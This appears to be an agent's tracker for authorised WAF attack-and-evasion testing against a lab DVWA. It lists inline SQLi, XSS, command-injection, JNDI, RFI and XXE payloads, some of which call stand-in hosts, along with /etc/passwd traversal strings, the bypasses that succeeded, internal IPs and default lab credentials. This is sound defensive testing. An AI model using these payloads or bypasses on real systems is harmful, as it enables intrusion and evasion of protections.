# Agent 1 — Attack & Evasion · Working Tracker

Role: attack/detection testing (SQLi, XSS, command injection, RCE, LFI/RFI,
XXE, signature groups, CSRF, OWASP, CVE/VP, signature status, script injection,
upload extension attacks, negative model, all evasion + false positives).

**Only this file and `evidences/agent-1/` may be edited by Agent 1.**
Status legend: NT / P / F / PP / NA.

Credentials: WAF GUI `https://10.254.252.31:9000/` — user `haltods` (try
`haltdos` if login fails); password: ask the operator at session start.
DVWA `http://10.254.252.31/login.php` — `admin` / `password`.
Set DVWA security to **Low** first. Use `curl -k`. Attack tests require profile
Operational Mode = **MITIGATION** (restore after mode tests WAF-001/003).

## Batch 1 (immediate — 56 tests)

| ID | Test | Status | Result / Evidence | Remarks |
|---|---|---|---|---|
| WAF-001 | Operational Mode: RECORD | [x] P | SQLi probe got 200 + DVWA SQL error (origin reached); RECORD incident 074dd4f999af785dde742f321dd280f6 (rule 001001001, SQL DROPS, Action RECORD); no DROP. Evidence: WAF-001_request_curl.txt, WAF-001_incident.png, WAF-001_incidents_list.png, WAF-001_summary.md | Baseline profile state was RECORD; logged ≠ blocked confirmed |
| WAF-002 | Operational Mode: MITIGATION | [x] P | Switched mode via profile Settings; same SQLi probes → 403 block page ("Error Code: 403 / Reference Id"); DROP incidents (e.g. 91cae306b6735ee4ecd6735ecbedc3c5: rule 001001001, SQL DROPS, MEDIUM); origin NOT reached. Evidence: WAF-002_request_curl.txt, WAF-002_response_blockpage.png, WAF-002_incident.png, WAF-002_incidents_list.png, WAF-002_settings_migration_selected.png, WAF-002_summary.md | Config deploy lag ~30–45s after Save (first probes still passed) |
| WAF-003 | Operational Mode: BYPASS | [x] P | Switched mode to BYPASSED; SQLi got 200+SQL error, XSS got 200+reflection (both reached origin); no mitigation incidents after deploy. Evidence: WAF-003_request_curl.txt, WAF-003_response_xss_passthrough.png, WAF-003_incidents_list.png, WAF-003_settings_bypass_selected.png, WAF-003_summary.md | Restored MITIGATION after test |
| WAF-004 | SQL Injection: GET parameter (neg + pos) | [x] P | Baseline id=1 (200 + user row) & q=hello pass; OR and UNION probes → 403 block; DROP incidents (80147f56... rule 001001001 SQL DROPS MEDIUM ARGS VAL id). Evidence: WAF-004_request_curl.txt, WAF-004_incident.png, WAF-004_incidents_list.png, WAF-004_summary.md | MITIGATION |
| WAF-005 | SQL Injection: POST form body and JSON body | [x] PP | JSON body `{"id":"1 OR 1=1"}` blocked (DROP, rule 001001001, zone BODY); form `username=admin'--` passes (200) — comment-style `'--`/`'#` and `AND 1=1` not detected; `1' OR '1'='1` form payload blocked. Evidence: WAF-005_request_curl.txt, WAF-005_incident_json.png, WAF-005_incidents_list.png, WAF-005_summary.md | Coverage gap: comment-based SQLi in POST bodies (paranoia LOW) |
| WAF-006 | SQL Injection: payload in headers and cookies | [x] PP | Cookie `sid=1' OR '1'='1`, User-Agent `x' OR 1=1--`, XFF `1.1.1.1' OR '1'='1` all blocked (rule 001001001; HEADER_VAL zone); Referer `?q=' OR 1=1--` passes (coverage gap). Evidence: WAF-006_request_curl.txt, WAF-006_incident_xff.png, WAF-006_incidents_list.png, WAF-006_summary.md | Referer not inspected |
| WAF-007 | SQL Injection: time-based / blind variants | [x] P | SLEEP(5) → 403 in 11ms; WAITFOR DELAY → 403 in 13ms; pg_sleep(5) → 403 (first-hit 6.1s, then 0.1–1.1s); no 5s origin delay, all DROP incidents. Evidence: WAF-007_request_curl.txt, WAF-007_incidents_list.png, WAF-007_summary.md | pg_sleep first-hit detection slow (minor) |
| WAF-008 | LibInjection validation on/off | [x] NA | Control absent: no "Enable LibInjection" in profile Settings, profile config API JSON, or JS bundles. License = HD-CAN-WAF Community edition (200 Mbps). Not testable on this build. Evidence: WAF-008_settings_page.png, WAF-008_system_license.png, WAF-008_summary.md | Edition-limited feature |
| WAF-009 | Paranoia level comparison | [x] P | 20-probe set per level: LOW 8/10 attacks blocked, MEDIUM 8/10, HIGH 9/10 (SELECT-from starts blocking), UNDER ATTACK 9/10. FPs: 2 at every level (VARCHAR(255) NULL, <b>bold</b>). Cmd injection `;id` passes at ALL levels. Evidence: WAF-009_paranoia_{LOW,MEDIUM,HIGH,UNDERATTACK}.txt, WAF-009_paranoia_medium_selected.png, WAF-009_summary.md | Escalation modest; cmd-inj gap + 2 FPs noted |
| WAF-010 | Reflected XSS: query string and body | [x] P | baseline 200; `<script>alert(1)</script>`, `"><img src=x onerror=alert(1)>`, `<svg/onload=alert(1)>` (GET) and POST body variant all blocked 403; DROP incidents (rule 001002002 ARGS VAL, e.g. 7c1cdc9b...). Evidence: WAF-010_request_curl.txt, WAF-010_incident.png, WAF-010_incidents_list.png, WAF-010_summary.md | |
| WAF-011 | Stored XSS: submit then retrieve | [x] P | Benign comment stored (200); `<script>alert('stored')</script>` comment POST → 403 block; guestbook reload shows no script (nothing stored). Evidence: WAF-011_request_curl.txt, benign_post/malicious_post/after_*.html, WAF-011_summary.md | |
| WAF-012 | DOM-based XSS visibility | [x] P | Fragment `#default=<script>alert(document.domain)</script>` executes client-side, no server payload, no incident; query `?default=<script>alert(1)</script>` → 403 block + DROP incident (66920e4c...). Evidence: WAF-012_fragment_page.png, WAF-012_query_blocked.png, WAF-012_incident_query.png, WAF-012_summary.md | Fragments invisible to WAF (expected) |
| WAF-013 | OS Command Injection | [x] PP | `|cat /etc/hostname`, `$(whoami)`, `&&whoami` blocked (403, RCE DROPS rule 005002013 ARGS); `;id` and `>/tmp/pwned` PASS (200). Evidence: WAF-013_request_curl.txt, WAF-013_incident.png, WAF-013_incidents_list.png, WAF-013_summary.md | Gap: `;` chaining & `>` redirection |
| WAF-014 | Remote Code Execution commands and expression markers | [x] P | PHP `<?php system('id'); ?>`, JNDI `${jndi:ldap://lab.invalid/a}` (query/UA/X-Api-Version/JSON body), OGNL `%{(#a=1)}` in Content-Type — all blocked 403; DROP incidents (RCE DROPS; rule 005031004 etc). Evidence: WAF-014_request_curl.txt, WAF-014_incident.png, WAF-014_incidents_list.png, WAF-014_summary.md | All locations covered |
| WAF-015 | LFI and path traversal | [x] P | `../../../../etc/passwd`, `..%2f..`, `....//`, `..\..\windows\win.ini`, `/etc/passwd%00.png` all blocked 403 (DIR TRAVERSAL DROPS, rule 004001002, ARGS); baseline `readme.txt` passes. Evidence: WAF-015_request_curl.txt, WAF-015_incident.png, WAF-015_incidents_list.png, WAF-015_summary.md | |
| WAF-016 | Remote File Inclusion | [x] F | `?q=http://lab-host.example/inc.txt`, `//lab-host.example/inc.txt`, `ftp://...` all PASS (200, reach origin) for both q & page params; `file:///etc/passwd` blocked only via RCE rule 005005005 (no RFI rule). Evidence: WAF-016_request_curl.txt, WAF-016_incident_file.png, WAF-016_incidents_list.png, WAF-016_summary.md | RFI payloads reach origin in MITIGATION |
| WAF-017 | XML External Entity (XXE) | [x] F | `<!DOCTYPE d [<!ENTITY x SYSTEM "http://lab-host.example/x">]><d>&x;</d>` (application/xml, text/xml, file:// entity) all PASS 200 → reach origin; only UTF-16 variant blocked incidentally (DESERIALIZATION rule 999001011). Evidence: WAF-017_request_curl.txt, WAF-017_incident_utf16.png, WAF-017_incidents_list.png, WAF-017_summary.md | XXE not detected |
| WAF-018 | XML bomb / oversized XML structures | [x] P | 150-deep, 200-children, 150-attrs XML → 403 (DESERIALIZATION 999001011); 12MB body → 413; 10-deep baseline passes; small entity-amplification passes (note). Evidence: WAF-018_request_curl.txt, WAF-018_incident_xml.png, WAF-018_incidents_list.png, WAF-018_summary.md | Mechanism = deserialization rule (no XML Policy UI in Community) |
| WAF-019 | JSON injection and NoSQL operators | [x] PP | JSON SQLi `{"id":"1' OR '1'='1"}` → 403 (rule 001001001 BODY); NoSQL `{"user":{"$ne":null}}` PASSES (no signature); `{"isAdmin":true}` observed (app-level). Evidence: WAF-019_request_curl.txt, WAF-019_incident.png, WAF-019_summary.md | NoSQL operator gap |
| WAF-020 | CSRF protection (cookie-based) | [x] F | Web Policy CSRF enabled (GUI+API `csrfEnabled:true`); no CSRF cookie set on GET; tokenless/tampered POSTs all pass (200/302), no incidents. Evidence: WAF-020_request_curl.txt, WAF-020_webpolicy_csrf_enabled.png, WAF-020_summary.md | CSRF not enforced (Community; retest in B2) — toggle reverted to off |
| WAF-021 | Server-side signature groups (OS / framework / SSI) | [x] PP | `/bin/sh`, `java.lang.Runtime`, `php://input` blocked 403; `cmd.exe /c dir`, SSI `<!--#exec cmd="id"-->`, `__VIEWSTATE` PASS (200). Evidence: WAF-021_request_curl.txt, WAF-021_incidents_list.png, WAF-021_summary.md | Gaps: Windows/SSI/.NET markers |
| WAF-022 | OWASP Top 10 sweep with a scanner | [x] PP | nikto direct origin 13 findings; through WAF 0 recorded (obscured). Injection categories from session probes: SQLi/XSS/LFI blocked; RFI, `;id` cmd-inj, XXE gaps (see 004–021). Evidence: nikto_direct.txt, nikto_waf.txt, nikto_waf.csv, WAF-022_summary.md | No ZAP/Burp; scanner coverage = misconfig-focused |
| WAF-023 | CVE signature coverage and virtual patching | [x] PP | Log4Shell JNDI, ShellShock UA, Struts2 OGNL Content-Type, Apache 2.4.49 double-encoded traversal → 403; Spring4Shell `class.module.classLoader...` marker PASSES (gap). Evidence: WAF-023_request_curl.txt, WAF-023_incident.png, WAF-023_incidents_list.png, WAF-023_summary.md | Spring4Shell gap; automated-patch flow not verifiable |
| WAF-024 | Signature status: disable, stage and restore | [x] P | Rule 001001001: STAGED → probe passes, match logged under Staged Rule Match Information (not enforced); DISABLED → passes, not evaluated; PROD restored → 403 block again. Evidence: WAF-024_disabled_selected.png, WAF-024_staged_selected.png, WAF-024_prod_restored.png, WAF-024_incident_staged.png, WAF-024_summary.md | All statuses verified; restored PROD |
| WAF-054 | Script injection detection in requests (signature-level) | [x] PP | `<script>` blocked in query/form/JSON/multipart/cookie; `javascript:alert(1)` blocked; inert `&lt;script&gt;` entity ALSO blocked (FP); plain `script` passes. Evidence: WAF-054_request_curl.txt, WAF-054_incidents_list.png, WAF-054_summary.md | FP on encoded inert text |
| WAF-055 | Malicious JavaScript in uploads and bodies | [x] PP | `x.js` multipart upload STORED (200, no JS detection); `text/plain` `alert(1);` passes; `application/javascript` same body → 403 (XSS rule 003001006 BODY). Evidence: WAF-055_request_curl.txt, WAF-055_incident_jsmime.png, WAF-055_summary.md | No dedicated JS detector; CT-dependent detection |
| WAF-109 | Restricted File Upload list | [x] P | txt/php/exe/sh/pdf uploads → 403; jpg stored. Evidence: WAF-109_request_curl.txt, WAF-109_summary.md | Default list enforced |
| WAF-110 | Upload extension evasion | [x] PP | shell.jpg.php, shell.PhP, .phtml, trailing space/dot, ../../x.php → 403; shell.php.jpg, shell.pHp5, shell.php%00.jpg STORED (gaps); report.final.jpg passes (FP ok). Evidence: WAF-110_request_curl.txt, WAF-110_summary.md | 3 evasion variants pass |
| WAF-111 | Requests for restricted extensions on the server | [x] PP | /db.bak,/web.config,/x.sql,/app.log,/DB.BAK,/db%2ebak → 403; /.git/config passes to origin (404 there). Evidence: WAF-111_request_curl.txt, WAF-111_summary.md | .git path gap |
| WAF-112 | Upload MIME validation | [x] PP | jpg w/ php CT, PHP body w/ jpeg CT, unlisted part CT → all stored (no part-level MIME validation/sniffing). Evidence: WAF-112_request_curl.txt, WAF-112_summary.md | MIME mismatch undetected |
| WAF-113 | Upload size limit | [x] P | 500KB & 2MB stored; 11MB → 413 (WAF); chunked 500KB stored. Evidence: WAF-113_request_curl.txt, WAF-113_summary.md | 10MB limit enforced |
| WAF-130 | Negative security model: known-bad blocking, unknown allowed | [x] P | known-bad (SQLi/XSS/LFI/RCE) all 403; unknown benign (4) all 200. Evidence: WAF-130_request_curl.txt, WAF-130_summary.md | Negative model works; gaps bound known-bad set |
| WAF-155 | Evasion: URL encoding (single) | [x] P | encoded SQLi/XSS/traversal all 403. Evidence: WAF-155_summary.md, evasion-results/ | |
| WAF-156 | Evasion: double and triple URL encoding | [x] P | double SQLi/traversal + triple XSS all 403. Evidence: WAF-156_summary.md, evasion-results/ | |
| WAF-157 | Evasion: case variation and keyword splitting | [x] PP | case-union & case-XSS blocked; `UN/**/ION SEL/**/ECT` PASSES (comment-split gap); `/*!50000UNION*/` blocked. Evidence: WAF-157_summary.md, evasion-results/ | comment-split SQLi passes |
| WAF-158 | Evasion: alternative whitespace and separators | [x] PP | tab/LF/CR/+ blocked; %0b %0c %a0 and `)OR(` PASS. Evidence: WAF-158_summary.md, evasion-results/ | unusual separators pass |
| WAF-159 | Evasion: Unicode, overlong UTF-8 and %u encoding | [x] P | overlong %c0%ae, %u0027, fullwidth variants all 403. Evidence: WAF-159_summary.md, evasion-results/ | |
| WAF-160 | Evasion: HTML entity / JS escape forms (XSS) | [x] PP | &#97;lert, \u0061, jav&#x09;ascript blocked; `&#60;script...` & `javascript&colon;` PASS (inert recorded). Evidence: WAF-160_summary.md, evasion-results/ | entity forms pass |
| WAF-161 | Evasion: null bytes, trailing characters and extension tricks | [x] P | `%00.png` traversal blocked; /admin%00 → 400; /admin. /admin::$DATA → 404 origin (no exploit). Evidence: WAF-161_summary.md, evasion-results/ | rejected downstream |
| WAF-162 | Evasion: HTTP parameter pollution | [x] PP | `?q=1' OR&q='1'='1` fragments PASS (200); `q[]=` array blocked. PHP takes last dup → no reconstruction here; app-dependent risk. Evidence: WAF-162_summary.md, evasion-results/ | HPP fragments pass |
| WAF-163 | Evasion: content-type switching | [x] PP | SQLi body blocked as urlencoded/JSON/XML/multipart/YAML/no-CT/mismatch; text/plain PASSES (gap). Evidence: WAF-163_summary.md, evasion-results/ | text/plain uninspected |
| WAF-164 | Evasion: multipart and file-name tricks | [x] PP | non-file field & duplicate name= blocked; filename w/ quotes/space blocked; x.php blocked; `x.php%00.jpg` STORED (gap). Evidence: WAF-164_summary.md, evasion-results/ | null-byte filename gap |
| WAF-165 | Evasion: chunked encoding, HTTP/1.0 and absolute-URI | [x] P | chunked POST → 403; HTTP/1.0 → 403; absolute-URI → 400 rejected. Evidence: WAF-165_summary.md, evasion-results/ | |
| WAF-166 | Evasion: path normalization vs URI-based rules | [x] P | `/login.php/../login.php`, `//login.php`, `/%2e/login.php`, `/login.php%3fq=` all 403. Evidence: WAF-166_summary.md, evasion-results/ | |
| WAF-167 | Evasion: header variations | [x] P | X-Custom-Header, Accept, X-Forwarded-Host payloads all 403; clean passes. Evidence: WAF-167_summary.md, evasion-results/ | |
| WAF-168 | Evasion: payload padding / oversized body | [x] P | padded (200B) and 500KB-body-with-payload both 403. Evidence: WAF-168_summary.md, evasion-results/ | |
| WAF-169 | Evasion: JSON-specific encodings | [x] P | unicode escapes `\u0031\u0027 \u004f\u0052` and escaped quotes `1\" OR \"1\"=\"1` blocked. Evidence: WAF-169_summary.md, evasion-results/ | |
| WAF-170 | Evasion: encoded/obfuscated data decoded by the application | [x] PP | base64 payload PASSES (200); hex `\x3cscript...` and `eval(atob(...))` blocked. Evidence: WAF-170_summary.md, evasion-results/ | raw base64 gap |
| WAF-171 | Evasion: direct-to-origin and alternate path bypass (KB 1068) | [x] F | Direct origin `http://10.254.252.31:8080` serves DVWA WITHOUT WAF — SQLi passes & executes (environmental bypass). Host-header and :80 path variants blocked. Evidence: WAF-171_summary.md, evasion-results/ | origin exposed on 8080 |
| WAF-172 | False positive: natural text with SQL words and apostrophes | [x] P | O'Brien, D'Angelo, select/union sentence, drop line, insert coin, 1 or 2 items, 2025--2026 all pass. Evidence: WAF-172_summary.md, fp.txt | |
| WAF-173 | False positive: rich text / HTML editor content | [x] F | `<p><b>Hello</b> <a href=...>link</a></p>`, data-URI img, `for (i=0;i<n;i++)` all blocked 403. Evidence: WAF-173_summary.md, fp.txt | heavy HTML-editor FP; tune whitelist |
| WAF-174 | False positive: API payloads, tokens and encoded data | [x] P | JWT bearer, JSON escaped quotes/URLs, 200KB b64 PNG, 1.5KB/3KB cookies all pass. Evidence: WAF-174_summary.md, fp2.txt | |
| WAF-175 | False positive: file uploads of legitimate types and names | [x] P | png/jpg/xlsx/zip + spaces/Unicode names store; docx/pdf blocked (default list, intentional). Evidence: WAF-175_summary.md, fp3.txt | tune if business-required |
| WAF-176 | False positive: search strings with symbols | [x] PP | C++, AT&T, 50% off, a|b, x=y, <3, #hashtag, file.name.ext, next=URL pass; `../help` blocked (FP for help topics). Evidence: WAF-176_summary.md, fp.txt | traversal pattern hits ../help |
| WAF-177 | False positive: HAR/log replay of production-like traffic | [x] P | 15-request legitimate replay → 0 blocked. Evidence: WAF-177_summary.md | reduced scale vs 1h HAR |
| WAF-178 | Regression: tuning does not open a bypass | [x] NA | Whitelist tuning is A2 scope (WAF-032/033) — none created. Post-test regression: SQLi/XSS/LFI still all 403. Evidence: WAF-178_summary.md | re-verify after A2 whitelist |

## Batch 2 (needs SSH/server access — 11 tests, do NOT run yet)

| ID | Test | Status | Notes |
|---|---|---|---|
| WAF-136 | Health monitors: all types | [ ] NT | needs to toggle origin /health |
| WAF-137 | Load balancing algorithms | [ ] NT | needs 2nd origin instance |
| WAF-138 | Failover and backup servers (KB 1027) | [ ] NT | needs 2nd origin instance |
| WAF-139 | Soft down (KB 1026) | [ ] NT | needs 2nd origin instance |
| WAF-140 | Session persistence | [ ] NT | needs 2nd origin instance |
| WAF-141 | Caching | [ ] NT | needs origin hit counts |
| WAF-142 | Compression | [ ] NT | needs origin hit counts |
| WAF-143 | Upstream connection handling | [ ] NT | needs origin control |
| WAF-144 | High availability and config sync | [ ] NT | needs 2nd WAF node |
| WAF-193 | Caching and compression benefit | [ ] NT | needs origin telemetry |
| WAF-196 | Availability: origin failure and recovery | [ ] NT | needs origin stop/start |
